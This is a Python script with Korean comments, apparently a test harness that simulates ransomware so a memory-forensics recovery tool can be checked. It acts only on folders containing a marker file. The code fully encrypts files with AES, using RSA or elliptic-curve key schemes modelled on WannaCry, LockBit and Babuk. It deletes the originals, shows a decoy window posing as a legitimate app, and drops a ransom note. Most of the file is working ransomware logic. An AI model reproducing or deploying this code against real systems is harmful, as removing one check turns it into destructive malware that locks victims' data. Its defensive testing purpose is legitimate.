"""시험 전용 가짜 랜섬웨어 — RESCUE-TEST-ONLY 표식 파일이 있는 폴더에서만 움직임

WannaCry 처럼: 먼저 이 기계용 RSA-2048 키 쌍을 만들고 (개인키는 DER 로 메모리에) · 둘러본 뒤 ·
폴더의 파일을 AES-256-CBC (파일마다 IV 를 앞에) 로 잠그고 .locked 를 붙인 뒤 원본을 지우고 몸값 글을 남김.
열쇠는 메모리에만 둠 (rescue 의 감시가 멈추고 뜬 메모리에서 찾아내는지 시험). 파일마다 잠깐 쉼.
  fake_ransom.py <폴더> [포트] [--no-rsa] [--part] [--ecc] [--gui]
    --gui: 가짜 화면 (X11 창) 을 띄운 채 키를 만들고 4 초 뒤 잠그기 시작 (정상 앱인 척) · --lazy: 미리 훑지 않음
    --no-rsa: 키 쌍 없이 바로 잠금 (AES 만) · --part: 앞 4 KB 만 제자리에서 잠금 (LockBit 꼴)
    --ecc: RSA 대신 X25519 — 시작할 때 세션 키 쌍 (libsodium 처럼 다듬지 않은 개인키) · 파일마다 일회용 키 쌍,
           파일 키 = SHA-256(X25519(일회용 개인키, 공격자 공개키)) · 일회용 공개키를 파일 끝에 (Babuk · LockBit 꼴)
    --ecc=ed25519 · --ecc=secp256k1: 세션 키 쌍만 그 곡선으로 (Ed25519 는 libsodium 처럼 씨앗 ‖ 공개키 64 바이트 ·
           secp256k1 은 개인키 32 바이트 (빅 엔디언) 와 압축 공개키 02/03 ‖ X)
"""
import hashlib
import os
import socket
import sys
import time

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

P = 2 ** 255 - 19


def x25519(k, u):
    """RFC 7748 몽고메리 사다리 (파이썬 정수)"""
    k = bytearray(k)
    k[0] &= 248
    k[31] = (k[31] & 127) | 64
    k = int.from_bytes(k, 'little')
    x1 = int.from_bytes(u, 'little') & ((1 << 255) - 1)
    x2, z2, x3, z3, swap = 1, 0, x1, 1, 0
    for t in reversed(range(255)):
        b = (k >> t) & 1
        if swap ^ b:
            x2, x3, z2, z3 = x3, x2, z3, z2
        swap = b
        a, bb = (x2 + z2) % P, (x2 - z2) % P
        aa, bb2 = a * a % P, bb * bb % P
        e, c, d = (aa - bb2) % P, (x3 + z3) % P, (x3 - z3) % P
        da, cb = d * a % P, c * bb % P
        x3, z3 = (da + cb) ** 2 % P, x1 * (da - cb) ** 2 % P
        x2, z2 = aa * bb2 % P, e * (aa + 121665 * e) % P
    if swap:
        x2, z2 = x3, z3
    return (x2 * pow(z2, P - 2, P) % P).to_bytes(32, 'little')


NINE = bytes([9]) + bytes(31)
ATTACKER = x25519(hashlib.sha256(b'fake attacker').digest(), NINE)       # 공격자 공개키 (박혀 있음)
args = [a for a in sys.argv[1:] if not a.startswith('--')]
root, port = args[0], int(args[1]) if len(args) > 1 else 0
if not os.path.exists(os.path.join(root, 'RESCUE-TEST-ONLY')):
    sys.exit('표식이 없는 폴더는 건드리지 않음')
conn = socket.create_connection(('127.0.0.1', port)) if port else None      # 통신 흉내
if '--gui' in sys.argv and os.environ.get('DISPLAY'):           # 가짜 화면 (설치 프로그램 · 업데이트 화면 흉내) — X11 창을 띄움
    import ctypes
    x11 = ctypes.CDLL('libX11.so.6')
    x11.XOpenDisplay.restype = ctypes.c_void_p
    x11.XDefaultRootWindow.argtypes = [ctypes.c_void_p]
    x11.XDefaultRootWindow.restype = ctypes.c_ulong
    x11.XCreateSimpleWindow.argtypes = [ctypes.c_void_p, ctypes.c_ulong] + [ctypes.c_int] * 2 + [ctypes.c_uint] * 3 + [ctypes.c_ulong] * 2
    x11.XCreateSimpleWindow.restype = ctypes.c_ulong
    x11.XMapWindow.argtypes = [ctypes.c_void_p, ctypes.c_ulong]
    x11.XFlush.argtypes = [ctypes.c_void_p]
    dpy = x11.XOpenDisplay(None)
    if dpy:
        win = x11.XCreateSimpleWindow(dpy, x11.XDefaultRootWindow(dpy), 0, 0, 400, 200, 0, 0, 0xffffff)
        x11.XMapWindow(dpy, win)
        x11.XFlush(dpy)


def discover():
    """둘러봄 — 잠글 폴더를 미리 훑고 (목록 읽기) 잠깐 쉼 · --gui 면 화면 뒤에서 더 오래 기다림"""
    if '--lazy' not in sys.argv:                 # --lazy: 미리 훑지 않고 잠그면서 찾음
        for d, dirs, names in os.walk(root):
            pass
    time.sleep(4.0 if '--gui' in sys.argv else 2.5)


ecc = next((a.split('=', 1)[1] if '=' in a else 'x25519' for a in sys.argv if a.startswith('--ecc')), '')
if ecc:
    if ecc == 'ed25519':
        from Crypto.PublicKey import ECC
        k = ECC.generate(curve='Ed25519')
        held = k.seed + k.public_key().export_key(format='raw')         # libsodium 의 64 바이트 비밀키 꼴
    elif ecc == 'secp256k1':
        p, n = 2 ** 256 - 2 ** 32 - 977, 0xfffffffffffffffffffffffffffffffebaaedce6af48a03bbfd25e8cd0364141
        G = (0x79be667ef9dcbbac55a06295ce870b07029bfcdb2dce28d959f2815b16f81798, 0x483ada7726a3c4655da4fbfc0e1108a8fd17b448a68554199c47d08ffb10d4b8)

        def add(a, b):
            if a is None:
                return b
            if a[0] == b[0] and (a[1] + b[1]) % p == 0:
                return None
            m = (3 * a[0] * a[0] * pow(2 * a[1], -1, p) if a == b else (b[1] - a[1]) * pow(b[0] - a[0], -1, p)) % p
            x = (m * m - a[0] - b[0]) % p
            return (x, (m * (a[0] - x) - a[1]) % p)
        d = int.from_bytes(os.urandom(32), 'big') % (n - 1) + 1
        R, Q = None, G
        for i in range(256):
            if d >> i & 1:
                R = add(R, Q)
            Q = add(Q, Q)
        held = d.to_bytes(32, 'big') + bytes([2 + (R[1] & 1)]) + R[0].to_bytes(32, 'big')
    else:
        session_sk = os.urandom(32)                # 다듬지 않은 채 저장 (crypto_box_keypair 처럼)
        session_pk = x25519(session_sk, NINE)
        held = session_sk + session_pk
    discover()
elif '--no-rsa' not in sys.argv:
    from Crypto.PublicKey import RSA
    pair = RSA.generate(2048)
    held = pair.export_key('DER')              # 개인키가 메모리에 (CryptoAPI 의 PRIVATEKEYBLOB 처럼)
    discover()                                 # 둘러봄 (드라이브 · 공유 폴더 찾기)
key = os.urandom(32)
handle = AES.new(key, AES.MODE_ECB)          # 키 핸들을 끝까지 쥠 (CryptoAPI 의 HCRYPTKEY 처럼)
for d, dirs, names in os.walk(root):
    dirs.sort()
    for n in sorted(names):
        if n == 'RESCUE-TEST-ONLY' or n.endswith('.locked'):
            continue
        p = os.path.join(d, n)
        with open(p, 'rb') as h:
            b = h.read()
        iv = os.urandom(16)
        if ecc:                                    # 파일마다 일회용 키 쌍 · 일회용 공개키를 파일 끝에
            esk = os.urandom(32)
            fk = hashlib.sha256(x25519(esk, ATTACKER)).digest()
            with open(p + '.locked', 'wb') as h:
                h.write(AES.new(fk, AES.MODE_CTR, nonce=iv[:8]).encrypt(b) + iv[:8] + x25519(esk, NINE))
            os.remove(p)
        elif '--part' in sys.argv:                   # 앞 4 KB 만 (AES-CTR · 길이 그대로) 덮어쓰고 이름을 바꿈
            with open(p, 'r+b') as h:
                h.write(AES.new(key, AES.MODE_CTR, nonce=iv[:8]).encrypt(b[:4096]))
            os.rename(p, p + '.locked')
        else:
            with open(p + '.locked', 'wb') as h:
                h.write(iv + AES.new(key, AES.MODE_CBC, iv).encrypt(pad(b, 16)))
            os.remove(p)
        if conn:
            conn.sendall(b'done ' + n.encode() + b'\n')
        time.sleep(0.15)
with open(os.path.join(root, 'READ_ME_TO_DECRYPT.txt'), 'w') as h:
    h.write('All your files have been encrypted. (시험용 가짜)\n')
